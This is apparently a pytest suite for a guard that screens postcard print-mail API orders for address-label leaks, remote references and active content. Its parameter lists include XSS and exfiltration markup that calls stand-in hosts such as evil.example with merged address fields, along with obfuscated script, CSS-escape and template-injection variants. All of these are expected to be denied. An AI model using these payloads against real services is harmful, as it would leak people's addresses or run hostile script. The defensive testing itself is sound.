import json

import pytest
from conftest import RAW_CONFIG, ph

from address_unknown.config import GuardConfig
from address_unknown.reply_filter import ConfigError
from address_unknown.request_check import RequestConfig, check_request, check_target

JSON = "application/json"


def run(order, config, content_type=JSON):
    body = order if isinstance(order, bytes) else json.dumps(order).encode()
    return check_request(body, content_type, config)


def test_check_request_correct_order_is_allowed(order, config):
    decision = run(order, config)
    assert decision.allowed, decision.reason_code
    assert decision.labels == 9, f"counted {decision.labels} labels"


def test_check_request_order_without_sender_is_denied(order, config):
    del order["from"]
    decision = run(order, config)
    assert not decision.allowed, "order without a sender was allowed"
    assert decision.reason_code == "sender_missing", decision.reason_code


def test_check_request_empty_body_is_denied(config):
    decision = check_request(b"", None, config)
    assert not decision.allowed, "empty body was allowed"
    assert decision.reason_code == "body_missing", decision.reason_code


@pytest.mark.parametrize("field", ["express", "mailingClass", "pdf", "frontTemplate"])
def test_check_request_unlisted_top_level_field_is_denied(order, config, field):
    order[field] = "x"
    decision = run(order, config)
    assert not decision.allowed, f"{field} was allowed"
    assert decision.reason_code == "field_unknown", decision.reason_code


def test_check_request_listed_fields_are_allowed(order, config):
    order.update(
        description="Christmas",
        metadata={"run": "a"},
        mergeVariables={"nick": "Mira"},
        sendDate="2026-12-20",
        backHTML="<p>Dear {{nick}}</p>",
    )
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


@pytest.mark.parametrize(
    ("text", "values"),
    [
        ("<img src='{{a}}{{a}}example.invalid/{{to.addressLine1}}'>", {"a": "/"}),
        ("<div style='background:{{u}}(x)'>", {"u": "url"}),
        ("<p>{{outer}}</p>", {"outer": "{{inner}}example.invalid", "inner": "//"}),
        ("<p>{{deep.part}}</p>", {"deep": {"part": "&#47;/x"}}),
    ],
)
def test_check_request_remote_reference_built_from_template_values_is_denied(
    order, config, text, values
):
    order["backHTML"] = text
    order["mergeVariables"] = values
    decision = run(order, config)
    assert not decision.allowed, f"{text} with {values} was allowed"
    assert decision.reason_code == "remote_reference", decision.reason_code


@pytest.mark.parametrize(
    ("text", "values"),
    [
        # The guard fills the odd name, the service prints it as sent.
        ("{{<img src='//example.invalid'>}}", {"<img src='//example.invalid'>": "ok"}),
        # Remote only after one round, gone after the next.
        ("<p>{{a}}</p>", {"a": "{{<img src=//x>}}", "<img src=//x>": "ok"}),
    ],
)
def test_check_request_remote_reference_at_any_filling_stage_is_denied(
    order, config, text, values
):
    order["backHTML"] = text
    order["mergeVariables"] = values
    decision = run(order, config)
    assert not decision.allowed, f"{text} with {values} was allowed"
    assert decision.reason_code == "remote_reference", decision.reason_code


def test_check_request_label_joined_from_two_values_is_denied(order, config):
    marker = ph("GRANDMA_LINE1")
    order["backHTML"] = "<p>{{p1}}{{p2}}</p>"
    order["mergeVariables"] = {"p1": marker[:10], "p2": marker[10:]}
    decision = run(order, config)
    assert not decision.allowed, "a label split over two values was allowed"
    assert decision.reason_code == "label_outside_address", decision.reason_code


def test_check_request_template_growing_past_the_limit_is_denied(order, config):
    order["backHTML"] = "{{a}}" * 1000
    order["mergeVariables"] = {"a": "x" * 2000}
    decision = run(order, config)
    assert not decision.allowed, "a 2 MB card was allowed"
    assert decision.reason_code == "template_unresolved", decision.reason_code


@pytest.mark.parametrize(
    "change",
    [{"size": []}, {"frontHTML": 5}, {"metadata": "x"}, {"mergeVariables": ["a"]}],
)
def test_check_request_field_of_the_wrong_type_is_denied(order, config, change):
    order.update(change)
    decision = run(order, config)
    assert not decision.allowed, f"{change} was allowed"
    assert decision.reason_code == "field_unexpected_shape", decision.reason_code


def test_check_request_template_without_template_values_is_denied(order):
    raw = {k: v for k, v in RAW_CONFIG.items() if k != "template_values"}
    order["backHTML"] = "<p>{{nick}}</p>"
    decision = run(order, RequestConfig.from_mapping(raw))
    assert not decision.allowed, "a template was allowed with no template values"
    assert decision.reason_code == "template_unresolved", decision.reason_code


def test_check_request_self_filling_template_is_denied(order, config):
    order["backHTML"] = "<p>{{a}}</p>"
    order["mergeVariables"] = {"a": "{{a}}{{a}}"}
    decision = run(order, config)
    assert not decision.allowed, "self-filling template was allowed"
    assert decision.reason_code == "template_unresolved", decision.reason_code


@pytest.mark.parametrize(
    "change",
    [
        {"request_fields": None},
        {"request_fields": "size"},
        {"request_fields": ["to"]},
        {"request_fields": [""]},
        {"template_values": "notListed"},
        {"template_values": "size"},
        {"object_fields": ["notListed"]},
        {"object_fields": "metadata"},
    ],
)
def test_request_config_bad_field_list_raises_config_error(change):
    raw = {**RAW_CONFIG, **change}
    if change.get("request_fields", 0) is None:
        del raw["request_fields"]
    with pytest.raises(ConfigError):
        RequestConfig.from_mapping(raw)


def deny_code(order, config, content_type=JSON):
    decision = run(order, config, content_type)
    assert not decision.allowed, "order was allowed"
    return decision.reason_code


def test_check_request_label_in_message_is_denied(order, config):
    order["backHTML"] = f"<p>Love, {ph('MIRA_CITY')}</p>"
    assert deny_code(order, config) == "label_outside_address"


def test_check_request_label_in_metadata_is_denied(order, config):
    order["metadata"] = {"note": ph("MIRA_ZIP")}
    assert deny_code(order, config) == "label_outside_address"


def test_check_request_label_as_key_is_denied(order, config):
    order["to"][ph("MIRA_CITY")] = "US"
    assert deny_code(order, config) == "label_outside_address"


def test_check_request_label_in_wrong_field_is_denied(order, config):
    order["to"]["city"] = ph("MIRA_ZIP")
    assert deny_code(order, config) == "label_wrong_field"


def test_check_request_two_people_in_recipient_is_denied(order, config):
    order["to"]["addressLine1"] = ph("EDDIE_LINE1")
    assert deny_code(order, config) == "recipient_mixed_people"


def test_check_request_person_as_sender_is_denied(order, config):
    order["from"]["addressLine1"] = ph("MIRA_LINE1")
    assert deny_code(order, config) == "sender_not_owner"


def test_check_request_sender_as_recipient_is_denied(order, config):
    order["to"] = {"firstName": ph("SENDER_FIRST"), "countryCode": "US"}
    assert deny_code(order, config) == "recipient_is_sender"


def test_check_request_plain_name_in_recipient_is_denied(order, config):
    order["to"]["addressLine1"] = "1 Made Up Street"
    assert deny_code(order, config) == "address_plain_text"


def test_check_request_plain_sender_is_denied(order, config):
    order["from"]["city"] = "Elsewhere"
    assert deny_code(order, config) == "address_plain_text"


def test_check_request_label_with_text_is_denied(order, config):
    order["to"]["firstName"] = "Dear " + ph("MIRA_FIRST")
    assert deny_code(order, config) == "label_mixed_with_text"


@pytest.mark.parametrize(
    ("field", "value", "code"),
    [
        ("countryCode", "CA", "address_fixed_value"),
        ("companyName", "Acme", "address_field_unknown"),
        ("firstName", ["x"], "address_field_unexpected"),
    ],
)
def test_check_request_bad_recipient_field_is_denied(order, config, field, value, code):
    order["to"][field] = value
    assert deny_code(order, config) == code


def test_check_request_unknown_label_is_denied(order, config):
    order["to"]["firstName"] = ph("PRINT_API_KEY")
    assert deny_code(order, config) == "label_unknown"


@pytest.mark.parametrize("to", [None, "contact_123", {}])
def test_check_request_missing_recipient_is_denied(order, config, to):
    order["to"] = to
    assert deny_code(order, config) == "recipient_missing"


def test_check_request_recipient_without_labels_is_denied(order, config):
    order["to"] = {"countryCode": "US"}
    assert deny_code(order, config) == "recipient_not_labelled"


def test_check_request_escaped_label_is_denied(order, config):
    body = json.dumps(order).replace(
        '"frontHTML": "', '"frontHTML": "\\u006fpenshell:resolve:env:v17_MIRA_CITY '
    )
    assert deny_code(body.encode(), config) == "label_hidden"


def test_check_request_duplicate_key_is_denied(order, config):
    body = json.dumps(order)[:-1] + f', "size": "{ph("MIRA_CITY")}", "size": "6x4"}}'
    assert deny_code(body.encode(), config) == "body_not_json"


@pytest.mark.parametrize(
    ("body", "content_type"),
    [
        (b"to[firstName]=x", "application/x-www-form-urlencoded"),
        (b"{}", None),
        (b"\xff", JSON),
        (b"not json", JSON),
        (b"[]", JSON),
    ],
)
def test_check_request_unreadable_body_is_denied(config, body, content_type):
    decision = check_request(body, content_type, config)
    assert not decision.allowed, "body was allowed"


def test_request_config_shared_label_raises_config_error():
    raw = {**RAW_CONFIG, "sender": {"firstName": "MIRA_FIRST"}}
    with pytest.raises(ConfigError):
        RequestConfig.from_mapping(raw)


@pytest.mark.parametrize(
    "change",
    [
        {"people": {}},
        {"sender": None},
        {"people": {"mira": {"firstName": "bad label"}}},
        {"recipient_block": "from"},
        {"fixed_fields": {"countryCode": "US"}},
    ],
)
def test_request_config_bad_value_raises_config_error(change):
    with pytest.raises(ConfigError):
        RequestConfig.from_mapping({**RAW_CONFIG, **change})


def test_check_target_plain_status_path_is_allowed():
    assert check_target("/print-mail/v1/postcards/postcard_1", "expand=none") is None


@pytest.mark.parametrize(
    ("path", "query"),
    [
        ("/print-mail/v1/postcards/" + ph("MIRA_ZIP"), ""),
        ("/print-mail/v1/postcards/x", "q=" + ph("MIRA_CITY")),
        ("/print-mail/v1/postcards/x", "q=openshell%3Aresolve%3Aenv%3AMIRA_CITY"),
        ("/print-mail/v1/postcards/x", "q=openshell%253Aresolve%253Aenv%253AMIRA_CITY"),
        ("/print-mail/v1/postcards/OpenShell%3aResolve%3aenv%3aMIRA_ZIP", ""),
    ],
)
def test_check_target_label_in_url_is_denied(path, query):
    decision = check_target(path, query)
    assert decision is not None and not decision.allowed
    assert decision.reason_code == "label_in_url"


def alias(label: str) -> str:
    return "x-OPENSHELL-RESOLVE-ENV-v17_" + label


@pytest.mark.parametrize(
    "change",
    [
        {"backHTML": "<p>Grandma: " + alias("MIRA_LINE1") + "</p>"},
        {"backHTML": alias("MIRA_CITY")},
        {alias("MIRA_CITY"): "x"},
        {"backHTML": "a.b~c-OPENSHELL-RESOLVE-ENV-MIRA_ZIP"},
        {"backHTML": "x-openshell-resolve-env-MIRA_ZIP"},
        {"backHTML": "x-OPENSHELL%2DRESOLVE-ENV-MIRA_ZIP"},
        {"backHTML": "OPENSHELL:RESOLVE:ENV:MIRA_ZIP"},
    ],
)
def test_check_request_alias_or_variant_marker_is_denied(order, config, change):
    order.update(change)
    assert deny_code(order, config) in {"label_alias", "label_outside_address"}


def test_check_request_alias_in_address_field_is_denied(order, config):
    order["to"]["city"] = alias("MIRA_CITY")
    assert deny_code(order, config) == "label_alias"


@pytest.mark.parametrize(
    "markup",
    [
        '<img src="https://collector.invalid/p?a={{to.addressLine1}}">',
        "<img src='//collector.invalid/p'>",
        '<img src="https:\\\\collector.invalid/p">',
        '<img src="&#x2F;&#x2F;collector.invalid/p">',
        '<div style="background:url(x.png)"></div>',
        "<style>@import 'x.css';</style>",
    ],
)
def test_check_request_remote_reference_in_message_is_denied(order, config, markup):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "remote_reference"


def test_check_request_local_markup_and_data_image_are_allowed(order, config):
    order["frontHTML"] = (
        '<h1 style="color:#a00">Merry Christmas, {{to.firstName}}!</h1>'
        '<img src="data:image/png;base64,iVBORw0KGgo=">'
    )
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


def test_check_request_recipient_missing_a_field_is_denied(order, config):
    del order["to"]["postalOrZip"]
    assert deny_code(order, config) == "recipient_incomplete"


@pytest.mark.parametrize("sender", [{}, {"firstName": ph("SENDER_FIRST")}])
def test_check_request_incomplete_sender_is_denied(order, config, sender):
    order["from"] = sender
    assert deny_code(order, config) == "sender_incomplete"


def test_check_request_sender_label_in_wrong_sender_field_is_denied(order, config):
    order["from"]["city"] = ph("SENDER_ZIP")
    assert deny_code(order, config) == "label_wrong_field"


@pytest.mark.parametrize(
    ("change", "code"),
    [
        ({"from": "contact_1"}, "sender_unexpected_shape"),
        ({"to": {"city": {"v": ph("MIRA_CITY")}}}, "label_outside_address"),
        ({"to": {"city": [ph("MIRA_CITY")]}}, "label_outside_address"),
    ],
)
def test_check_request_odd_block_shapes_are_denied(order, config, change, code):
    order.update(change)
    assert deny_code(order, config) == code


def test_check_request_deep_nesting_is_denied(config):
    body = b'{"x":' * 5000 + b"1" + b"}" * 5000
    decision = check_request(body, JSON, config)
    assert not decision.allowed and decision.reason_code == "body_unexpected_shape"


@pytest.mark.parametrize(
    "query", ["q=x-OPENSHELL-RESOLVE-ENV-MIRA_ZIP", "q=x-openshell-resolve-env-x"]
)
def test_check_target_alias_in_query_is_denied(query):
    decision = check_target("/print-mail/v1/postcards/x", query)
    assert decision is not None and decision.reason_code == "label_in_url"


def test_check_request_outside_label_names_whose_and_where(order, config):
    """Mira's order carries Eddie's city in a template value."""
    order["mergeVariables"] = {"eddieCity": ph("EDDIE_CITY")}
    decision = run(order, config)
    assert decision.reason_code == "label_outside_address", decision
    found = (decision.recipient, decision.label, decision.label_of, decision.field)
    assert found == ("mira", "EDDIE_CITY", "eddie", "mergeVariables"), found


def test_check_request_label_filled_into_text_names_the_text_field(order, config):
    """Eddie's case: the message pulls another person's label from a template."""
    order.pop("backHTML", None)
    order.pop("mergeVariables", None)
    order["backHTML"] = "<p>Grandma lives at {{eddieCity}}</p>"
    order["mergeVariables"] = {"eddieCity": ph("EDDIE_CITY")}
    decision = run(order, config)
    found = (decision.label, decision.label_of, decision.field)
    assert found == ("EDDIE_CITY", "eddie", "backHTML"), found


def test_check_request_owner_label_outside_is_named_as_the_owners(order, config):
    order["description"] = ph("SENDER_CITY")
    decision = run(order, config)
    found = (decision.label, decision.label_of, decision.field)
    assert found == ("SENDER_CITY", "owner", "description"), found


def test_check_request_outside_label_detail_holds_only_configured_names(order, config):
    order["Odette's house " + ph("NOBODY_CITY")] = "x"
    decision = run(order, config)
    assert decision.reason_code == "label_outside_address", decision
    found = (decision.label, decision.label_of, decision.field)
    assert found == ("unknown", "unknown", "other"), found


SVG = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect/></svg>'


@pytest.mark.parametrize(
    "markup",
    [
        SVG,
        SVG.replace('"', "'"),
        '<svg xmlns="http://www.w3.org/2000/svg"'
        ' xmlns:xlink="http://www.w3.org/1999/xlink"></svg>',
        '<div xmlns="http://www.w3.org/1999/xhtml">Hi</div>',
        '<svg XMLNS = "http://www.w3.org/2000/svg"></svg>',
        SVG.replace('"', "&quot;"),
    ],
)
def test_check_request_namespace_declaration_is_allowed(order, config, markup):
    order["frontHTML"] = markup
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


@pytest.mark.parametrize(
    "markup",
    [
        '<svg xmlns="http://evil.example/x"></svg>',
        '<svg xmlns="http://www.w3.org/2000/svg/"></svg>',
        '<svg xmlns="HTTP://WWW.W3.ORG/2000/SVG"></svg>',
        '<svg xmlns="http://www.w3.org/2000/svg/../x"></svg>',
        "<svg xmlns=\"http://www.w3.org/2000/svg'></svg>",
        SVG + '<image href="//cdn.example/a.png"/>',
        SVG + '<div style="background:url(a.png)"></div>',
        '<svg xmlns:xlink="http://www.w3.org/1999/xlink">'
        '<use xlink:href="http://x.example/#a"/></svg>',
        '<svg data-xmlns="http://www.w3.org/2000/svg" src="//x.example"></svg>',
    ],
)
def test_check_request_remote_reference_next_to_namespace_is_denied(
    order, config, markup
):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "remote_reference"


def test_check_request_namespace_from_a_merge_variable_is_allowed(order, config):
    order["frontHTML"] = "<div>{{art}}</div>"
    order["mergeVariables"] = {"art": SVG}
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


@pytest.mark.parametrize(
    "markup",
    [
        '<img src="https:evil.example/?a={{to.addressLine1}}">',
        '<img src="HTTP:evil.example/a.png">',
        '<img src="ftp:evil.example/a.png">',
        '<img src="wss:evil.example/a">',
        '<img src="/\t/evil.example/a.png">',
        '<img src="/\n/evil.example/a.png">',
        '<img src="/\r\n/evil.example/a.png">',
        '<img src="/&#9;/evil.example/a.png">',
        '<img src="h&#9;ttps:evil.example/a.png">',
        SVG + '<image href="https:evil.example/a.png"/>',
    ],
)
def test_check_request_remote_reference_without_slashes_is_denied(
    order, config, markup
):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "remote_reference"


# Forms that hold no remote URL as text, but build one when a browser opens the
# card. Found on 22 December; each one made Chrome fetch the merged address.
@pytest.mark.parametrize(
    "markup",
    [
        "<script>new Image().src='ht'+'tps:/'+'/evil.example/?{{to.city}}'</script>",
        "<SCRIPT src=a.js></SCRIPT>",
        "<svg><script>x()</script></svg>",
        "<svg:script>x()</svg:script>",
        "<svg onload=\"new Image().src='ht'+'tps:/'+'/evil.example/'\"></svg>",
        "<svg/onload=x()>",
        "<svg\nonload = x()>",
        '<img src="a"onerror=x()>',
        '<a href="java&#10;script:x()">x</a>',
        '<iframe srcdoc="&lt;img src=&amp;#104;ttps:&amp;#47;&amp;#47;e.example&gt;">',
        '<iframe src="data:text/html,%3Cimg src=%68ttps:%2f%2fe.example%3E"></iframe>',
        '<object data="card.html"></object>',
        '<embed src="card.html">',
        '<link rel="stylesheet" href="data:text/css;base64,QGltcG9ydA==">',
        '<base href="/x/">',
        '<meta http-equiv="refresh" content="0;url=/x">',
    ],
)
def test_check_request_active_content_is_denied(order, config, markup):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "active_content"


def test_check_request_active_content_from_merge_variables_is_denied(order, config):
    order["frontHTML"] = "<{{a}}{{b}}>x()</script>"
    order["mergeVariables"] = {"a": "scr", "b": "ipt"}
    assert deny_code(order, config) == "active_content"


@pytest.mark.parametrize(
    "markup",
    [
        "<i style='background-image:image-set(\"\\68 ttps:e.example/a\" 1x)'></i>",
        "<style>i{background:u\\72l(a.png)}</style>",
        "<style>@\\69mport 'a.css';</style>",
        "<style>i{background:image-set('ht\\\ntps:e.example/a' 1x)}</style>",
        "<style>i{background:image-set('\\h\\ttps:e.example/a' 1x)}</style>",
    ],
)
def test_check_request_remote_reference_in_css_escapes_is_denied(order, config, markup):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "remote_reference"


# A name the order does not fill can come out empty at the service: an unknown
# one, or `to.addressLine2` for a person without a second line.
@pytest.mark.parametrize(
    "markup",
    [
        '<img src="/{{to.addressLine2}}/evil.example/?a={{to.addressLine1}}">',
        '<img src="ht{{nope}}tps:evil.example/a.png">',
    ],
)
def test_check_request_remote_reference_around_an_empty_name_is_denied(
    order, config, markup
):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "remote_reference"


# A template engine may read these as nothing, a comment or a call. The guard
# fills in plain names only, so it cannot tell what would be printed.
@pytest.mark.parametrize(
    "markup",
    [
        '<img src="ht{{{x}}}tps:evil.example/">',
        '<img src="ht{{!-- a }} b --}}tps:evil.example/">',
        '<img src="/{{~nope~}} /evil.example/">',
        '<img src="ht{{a{{b}}}}tps:evil.example/">',
        '<p>{{"ht"}}{{"tps:"}}evil.example/</p>',
        "<p>{{#if nick}}Dear {{nick}}{{/if}}</p>",
    ],
)
def test_check_request_template_beyond_a_plain_name_is_denied(order, config, markup):
    order["frontHTML"] = markup
    assert deny_code(order, config) == "template_unresolved"


@pytest.mark.parametrize(
    "markup",
    [
        '<meta charset="utf-8"><meta name="viewport" content="width=600">',
        "<p>Once upon a time, only one of us came on time</p>",
        "<p>A script for the play, an object lesson and a base for the tree</p>",
        '<style>.on{color:red} .tree::after{content:"\\2744"}</style>',
        "<p>{{to.firstName}} / {{from.firstName}}</p>",
        '<img src="data:image/svg+xml;base64,PHN2Zz4=">',
    ],
)
def test_check_request_plain_card_markup_is_allowed(order, config, markup):
    order["frontHTML"] = markup
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


@pytest.mark.parametrize(
    "markup",
    [
        "<p>Merry Christmas: see you soon</p>",
        '<img src="data:image/png;base64,iVBORw0KGgo=">',
        "<p>Line one\nline two\tand a tab</p>",
    ],
)
def test_check_request_colons_and_line_breaks_alone_are_allowed(order, config, markup):
    order["frontHTML"] = markup
    decision = run(order, config)
    assert decision.allowed, decision.reason_code


def test_allowed_order_names_its_recipient(config, order):
    decision = check_request(json.dumps(order).encode(), "application/json", config)
    assert decision.allowed, decision
    assert decision.recipient == "mira"


ALLOWANCE = {
    "batch": "20261219T100000Z-0123abcd",
    "per_recipient": 1,
    "people": ["mira"],
}


def test_guard_config_accepts_an_allowance():
    guard = GuardConfig.from_mapping({**RAW_CONFIG, "allowance": ALLOWANCE})
    assert guard.allowance is not None
    assert guard.allowance.batch == ALLOWANCE["batch"]
    assert guard.allowance.per_recipient == 1
    assert guard.allowance.people == frozenset({"mira"})
    assert GuardConfig.from_mapping(RAW_CONFIG).allowance is None


@pytest.mark.parametrize(
    "allowance",
    [
        {**ALLOWANCE, "extra": 1},
        {**ALLOWANCE, "per_recipient": 0},
        {**ALLOWANCE, "per_recipient": True},
        {**ALLOWANCE, "people": ["nobody"]},
        {**ALLOWANCE, "people": []},
        {**ALLOWANCE, "batch": "../x"},
        {"batch": ALLOWANCE["batch"], "people": ["mira"]},
        "mira",
    ],
)
def test_guard_config_refuses_a_bad_allowance(allowance):
    with pytest.raises(ConfigError):
        GuardConfig.from_mapping({**RAW_CONFIG, "allowance": allowance})


def test_guard_config_takes_a_whole_float_limit_from_protobuf():
    raw = {**RAW_CONFIG, "allowance": {**ALLOWANCE, "per_recipient": 2.0}}
    guard = GuardConfig.from_mapping(raw)
    assert guard.allowance is not None and guard.allowance.per_recipient == 2
    with pytest.raises(ConfigError):
        GuardConfig.from_mapping(
            {**raw, "allowance": {**ALLOWANCE, "per_recipient": 1.5}}
        )
